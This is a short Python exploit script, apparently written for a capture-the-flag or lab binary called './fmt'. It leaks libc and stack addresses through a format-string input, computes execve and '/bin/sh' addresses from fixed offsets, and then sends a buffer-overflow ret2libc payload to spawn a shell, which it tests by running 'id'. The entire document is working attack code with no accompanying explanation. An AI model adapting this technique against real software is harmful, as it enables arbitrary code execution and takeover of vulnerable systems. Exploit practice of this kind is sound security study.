#!/usr/bin/env python3
import os, pty, subprocess, re, sys, time, select, termios, tty

STDIN_OFF=0x2365a0; EXECVE_OFF=0xea300; BINSH_OFF=0x1cb167
RET=0x804901f
P6_DELTA=0x5c
ARGV_OFF=200

def rd(fd,t=1.0):
    out=b''; end=time.time()+t
    while time.time()<end:
        r,_,_=select.select([fd],[],[],0.05)
        if r:
            try: d=os.read(fd,8192)
            except OSError: break
            if not d: break
            out+=d
    return out

def main():
    m,s=pty.openpty()
    p=subprocess.Popen(['./fmt'],stdin=s,stdout=s,stderr=s,close_fds=True)
    os.close(s)
    tty.setraw(m)
    o=rd(m,0.4)
    os.write(m,b'%2$p.%6$p\n'); o+=rd(m,0.5)
    nums=re.findall(rb'0x[0-9a-fA-F]+',o)
    leak2=int(nums[0],16); leak6=int(nums[1],16)
    base=leak2-STDIN_OFF; execve=base+EXECVE_OFF; binsh=base+BINSH_OFF
    bufa=leak6-P6_DELTA; argv=bufa+ARGV_OFF
    info='leak2=%#x leak6=%#x base=%#x execve=%#x binsh=%#x bufa=%#x argv=%#x'%(
        leak2,leak6,base,execve,binsh,bufa,argv)
    print(info)
    pl=b'A'*112
    pl+=execve.to_bytes(4,'little')+RET.to_bytes(4,'little')
    pl+=binsh.to_bytes(4,'little')+argv.to_bytes(4,'little')+(0).to_bytes(4,'little')
    pl+=b'B'*(ARGV_OFF-len(pl))
    pl+=binsh.to_bytes(4,'little')+(0).to_bytes(4,'little')
    pl+=b'\n'
    os.write(m,pl); after=rd(m,0.8)
    os.write(m,b'id\n'); after+=rd(m,1.2)
    os.write(m,b'echo M12345\n'); after+=rd(m,1.2)
    st=p.poll()
    print('poll=%s'%st)
    print('AFTER=%r'%after.decode('latin1'))
    try:p.kill()
    except:pass
    os.close(m)
    return after

if __name__=='__main__':
    main()
